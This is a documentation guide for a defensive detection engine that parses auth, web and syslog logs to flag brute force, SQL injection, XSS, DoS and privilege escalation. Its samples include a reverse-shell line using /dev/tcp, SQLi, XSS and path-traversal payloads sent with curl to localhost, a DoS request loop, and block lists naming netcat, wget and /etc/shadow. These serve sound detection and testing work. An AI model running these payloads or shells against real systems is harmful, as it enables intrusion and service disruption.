# 🔍 Enhanced Detection Engine Guide

Comprehensive guide for the upgraded detection engine that handles real-world log formats and advanced attack patterns.

## Overview

The enhanced detection engine provides:
- **Real-world log parsing** for auth.log, nginx/apache logs
- **Advanced pattern matching** with regex-based attack detection
- **Sliding window logic** for threshold-based alerts
- **Alert deduplication** to prevent spam
- **Performance optimization** with statistics tracking
- **Multiple alert types** per log entry

## Supported Log Formats

### 1. SSH Authentication Logs (`auth.log`)

**Supported Patterns:**
```bash
# Failed SSH login
Failed password for invalid user admin from 192.168.1.100 port 22 ssh2

# Successful SSH login  
Accepted password for admin from 192.168.1.100 port 22 ssh2

# Root login (critical)
Accepted password for root from 192.168.1.100 port 22 ssh2

# Invalid user attempts
Invalid user hacker from 192.168.1.100

# Sudo commands
sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/cat /etc/shadow

# Sudo failures
sudo: pam_unix(sudo:auth): authentication failure; user=admin

# SU failures
su: FAILED SU (to root) admin on pts/0
```

### 2. Web Server Logs (nginx/apache)

**Supported Formats:**
```bash
# Nginx Combined Log Format
192.168.1.100 - - [25/Dec/2024:10:30:45 +0000] "GET /index.php?id=1' OR 1=1-- HTTP/1.1" 200 1234 "-" "Mozilla/5.0"

# Apache Common Log Format  
192.168.1.100 - - [25/Dec/2024:10:30:45 +0000] "POST /login.php HTTP/1.1" 200 567

# With attack payloads
192.168.1.100 - - [25/Dec/2024:10:30:45 +0000] "GET /search?q=<script>alert('xss')</script> HTTP/1.1" 200 890
```

### 3. System Logs (`syslog`)

**Supported Patterns:**
```bash
# Reverse shell attempts
Dec 25 10:30:45 server bash -i >& /dev/tcp/192.168.1.100/4444 0>&1

# Process execution
Dec 25 10:30:45 server systemd[1]: Started malicious.service

# Network connections
Dec 25 10:30:45 server kernel: TCP: request_sock_TCP: Possible SYN flooding
```

## Detection Modules

### 1. Enhanced SSH Detection

**Detects:**
- **SSH Brute Force**: 5+ failed attempts in 60 seconds
- **Failed Logins**: 3+ failures in 5 minutes  
- **Root Logins**: Any root SSH access (critical alert)
- **Invalid Users**: Attempts with non-existent usernames

**Configuration:**
```javascript
const BRUTE_FORCE_THRESHOLD = 5;
const BRUTE_FORCE_WINDOW = 60 * 1000; // 1 minute
const FAILED_LOGIN_THRESHOLD = 3;
const FAILED_LOGIN_WINDOW = 5 * 60 * 1000; // 5 minutes
```

**Alert Types:**
- `ssh_brute_force` (critical)
- `ssh_failed_login` (high)
- `ssh_root_login` (critical)

### 2. Advanced Web Attack Detection

**Detects:**
- **SQL Injection**: Multiple pattern matching
- **Cross-Site Scripting (XSS)**: Script injection detection
- **Path Traversal**: Directory traversal attempts
- **Command Injection**: System command execution
- **Suspicious Activity**: Unusual user agents, status codes

**SQL Injection Patterns:**
```javascript
// Union-based injection
/union\s+(?:all\s+)?select|select\s+.*\s+from/i

// Boolean-based injection  
/'|\%27)\s*(?:or|and)\s*(?:'|\%27)?(?:1\s*=\s*1|true)/i

// Error-based injection
/(?:drop\s+table|truncate\s+table|alter\s+table)/i
```

**XSS Patterns:**
```javascript
// Script tags
/<script[^>]*>.*?<\/script>/i

// Event handlers
/on(?:load|error|click|mouseover|focus|blur)\s*=/i

// JavaScript protocols
/javascript\s*:/i
```

**Alert Types:**
- `sqli` (critical)
- `xss` (high)
- `path_traversal` (high)
- `command_injection` (critical)
- `web_suspicious` (medium)

### 3. DoS/DDoS Detection

**Detects:**
- **High-Frequency DoS**: 100+ requests in 10 seconds
- **Burst DoS**: 50+ requests in 5 seconds
- **Slow DoS**: 500+ requests in 1 minute
- **Pattern Analysis**: Automated request detection

**Configuration:**
```javascript
const DOS_THRESHOLD = 100; // requests per window
const DOS_WINDOW = 10 * 1000; // 10 seconds
const BURST_THRESHOLD = 50;
const BURST_WINDOW = 5 * 1000; // 5 seconds
```

**Alert Types:**
- `dos_flood` (critical)
- `dos_burst` (high)
- `dos_slow` (medium)

### 4. Privilege Escalation Detection

**Detects:**
- **Dangerous Sudo Commands**: System-critical operations
- **Critical Commands**: Always-alert commands
- **Sudo Brute Force**: Multiple sudo failures
- **SU Failures**: Switch user attempts

**Dangerous Commands:**
```javascript
const DANGEROUS_COMMANDS = [
  'rm -rf', 'dd if=', 'mkfs', 'fdisk',
  'iptables', 'ufw', 'systemctl', 'service',
  'crontab', 'nc ', 'netcat', 'curl', 'wget',
  '/etc/passwd', '/etc/shadow', '/etc/sudoers'
];
```

**Critical Commands:**
```javascript
const CRITICAL_COMMANDS = [
  '/etc/shadow', '/etc/sudoers', 'passwd root',
  'usermod -a -G sudo', 'chmod 777', 'rm -rf /'
];
```

**Alert Types:**
- `privilege_escalation` (high)
- `privilege_escalation_critical` (critical)
- `sudo_brute_force` (high)
- `su_failure` (high/critical)

## Performance Features

### 1. Sliding Window Logic

**Benefits:**
- Accurate threshold tracking over time
- Automatic cleanup of old data
- Memory-efficient storage
- Real-time analysis

**Implementation:**
```javascript
function getOrCreateTimeWindow(storage, key, now, windowSize) {
  const existing = storage.get(key) || [];
  const filtered = existing.filter(timestamp => now - timestamp < windowSize);
  storage.set(key, filtered);
  return filtered;
}
```

### 2. Alert Deduplication

**Features:**
- Cooldown periods prevent alert spam
- Per-IP and per-attack-type tracking
- Configurable cooldown times
- Automatic cleanup of old alerts

**Example:**
```javascript
function shouldSkipAlert(alertKey, now, cooldownMs) {
  const lastAlert = alertHistory.get(alertKey);
  return lastAlert && (now - lastAlert) < cooldownMs;
}
```

### 3. Performance Monitoring

**Metrics Tracked:**
- Total logs processed
- Total alerts generated
- Average processing time
- Alert rate (alerts per log)
- Logs per second throughput

**Access Stats:**
```javascript
const stats = detectionEngine.getStats();
console.log(`Processing: ${stats.avgProcessingTime}ms avg`);
console.log(`Throughput: ${stats.logsPerSecond} logs/sec`);
console.log(`Alert rate: ${stats.alertRate * 100}%`);
```

## Configuration and Tuning

### 1. Threshold Adjustment

**SSH Brute Force:**
```javascript
// More sensitive (3 attempts in 30 seconds)
const BRUTE_FORCE_THRESHOLD = 3;
const BRUTE_FORCE_WINDOW = 30 * 1000;

// Less sensitive (10 attempts in 2 minutes)
const BRUTE_FORCE_THRESHOLD = 10;
const BRUTE_FORCE_WINDOW = 2 * 60 * 1000;
```

**DoS Detection:**
```javascript
// High-traffic environment
const DOS_THRESHOLD = 500;
const DOS_WINDOW = 10 * 1000;

// Low-traffic environment  
const DOS_THRESHOLD = 50;
const DOS_WINDOW = 10 * 1000;
```

### 2. Custom Attack Patterns

**Add SQL Injection Pattern:**
```javascript
const CUSTOM_SQLI_PATTERNS = [
  /your_custom_pattern_here/i,
  /another_pattern/i
];

// Add to existing patterns
SQL_INJECTION_PATTERNS.push(...CUSTOM_SQLI_PATTERNS);
```

**Add Dangerous Command:**
```javascript
const CUSTOM_DANGEROUS_COMMANDS = [
  'your_dangerous_command',
  'another_command'
];

DANGEROUS_COMMANDS.push(...CUSTOM_DANGEROUS_COMMANDS);
```

### 3. Environment-Specific Tuning

**Development Environment:**
```javascript
// More verbose logging
process.env.NODE_ENV = 'development';

// Lower thresholds for testing
const DOS_THRESHOLD = 10;
const BRUTE_FORCE_THRESHOLD = 2;
```

**Production Environment:**
```javascript
// Optimized thresholds
const DOS_THRESHOLD = 200;
const BRUTE_FORCE_THRESHOLD = 5;

// Longer cooldowns
const ALERT_COOLDOWN = 5 * 60 * 1000; // 5 minutes
```

## Testing and Validation

### 1. Run Detection Tests

```bash
# Test enhanced detection engine
node test-enhanced-detection.js

# Test with real log samples
node test-integration.js

# Test attack lab integration
./test-attack-lab.sh
```

### 2. Manual Testing

**SSH Brute Force Test:**
```bash
# Generate failed SSH attempts
for i in {1..6}; do
  echo "$(date '+%b %d %H:%M:%S') $(hostname) sshd[$$]: Failed password for admin from 192.168.1.100 port 22 ssh2" | sudo tee -a /var/log/auth.log
  sleep 1
done
```

**Web Attack Test:**
```bash
# SQL injection test
curl "http://localhost:3002/rest/products/search?q=' OR 1=1--"

# XSS test  
curl "http://localhost:3002/rest/products/search?q=<script>alert('xss')</script>"

# Path traversal test
curl "http://localhost:3002/rest/products/search?q=../../../etc/passwd"
```

**DoS Test:**
```bash
# Generate rapid requests
for i in {1..50}; do
  curl -s "http://localhost:3002/rest/products/search?q=dos_test_$i" &
done
wait
```

### 3. Validation Checklist

- [ ] SSH brute force detection triggers after 5 failed attempts
- [ ] Root SSH logins generate critical alerts
- [ ] SQL injection patterns are detected in web logs
- [ ] XSS payloads trigger high-severity alerts
- [ ] DoS attacks are detected with correct thresholds
- [ ] Privilege escalation commands generate alerts
- [ ] Alert deduplication prevents spam
- [ ] Performance metrics are tracked correctly

## Troubleshooting

### 1. No Alerts Generated

**Check Log Parsing:**
```javascript
const parsed = parseLog('auth', logLine);
console.log('Parsed:', JSON.stringify(parsed, null, 2));
```

**Check Detection Logic:**
```javascript
const alerts = analyze(parsed, 'test-agent');
console.log('Alerts:', alerts);
```

**Verify Thresholds:**
```javascript
// Check if thresholds are too high
console.log('Current threshold:', BRUTE_FORCE_THRESHOLD);
console.log('Current window:', BRUTE_FORCE_WINDOW);
```

### 2. Too Many Alerts

**Increase Cooldowns:**
```javascript
const ALERT_COOLDOWN = 5 * 60 * 1000; // 5 minutes instead of 30 seconds
```

**Raise Thresholds:**
```javascript
const DOS_THRESHOLD = 200; // Instead of 100
const BRUTE_FORCE_THRESHOLD = 10; // Instead of 5
```

**Check for False Positives:**
```javascript
// Review alert patterns
const stats = detectionEngine.getStats();
console.log('Alert rate:', stats.alertRate);
```

### 3. Performance Issues

**Monitor Processing Time:**
```javascript
const stats = detectionEngine.getStats();
if (stats.avgProcessingTime > 100) {
  console.warn('High processing time detected');
}
```

**Optimize Patterns:**
```javascript
// Use more specific regex patterns
// Avoid complex lookaheads/lookbehinds
// Cache compiled patterns
```

**Memory Management:**
```javascript
// Ensure cleanup functions are running
cleanOldEntries(Date.now());

// Monitor memory usage
console.log('Memory usage:', process.memoryUsage());
```

## Best Practices

### 1. Pattern Development

- **Test patterns thoroughly** before deployment
- **Use specific patterns** to reduce false positives
- **Document pattern sources** and reasoning
- **Regular expression optimization** for performance

### 2. Threshold Tuning

- **Start conservative** with higher thresholds
- **Monitor false positive rates** in production
- **Adjust based on environment** (dev vs prod)
- **Document threshold changes** and reasoning

### 3. Alert Management

- **Implement proper cooldowns** to prevent spam
- **Use appropriate severity levels** for different attacks
- **Include relevant context** in alert descriptions
- **Track alert effectiveness** and tune accordingly

### 4. Performance Optimization

- **Regular cleanup** of old data structures
- **Monitor processing times** and optimize bottlenecks
- **Use efficient data structures** for sliding windows
- **Profile detection modules** for performance issues

---

## Support and Maintenance

### Regular Tasks

1. **Review detection effectiveness** monthly
2. **Update attack patterns** based on new threats
3. **Tune thresholds** based on false positive rates
4. **Monitor performance metrics** for degradation
5. **Test with new log formats** as systems change

### Monitoring

- **Alert volume trends** over time
- **Processing performance** metrics
- **False positive rates** by attack type
- **Coverage gaps** in detection rules

### Updates

- **New attack patterns** from threat intelligence
- **Performance optimizations** based on profiling
- **Bug fixes** for edge cases in log parsing
- **Feature enhancements** based on operational needs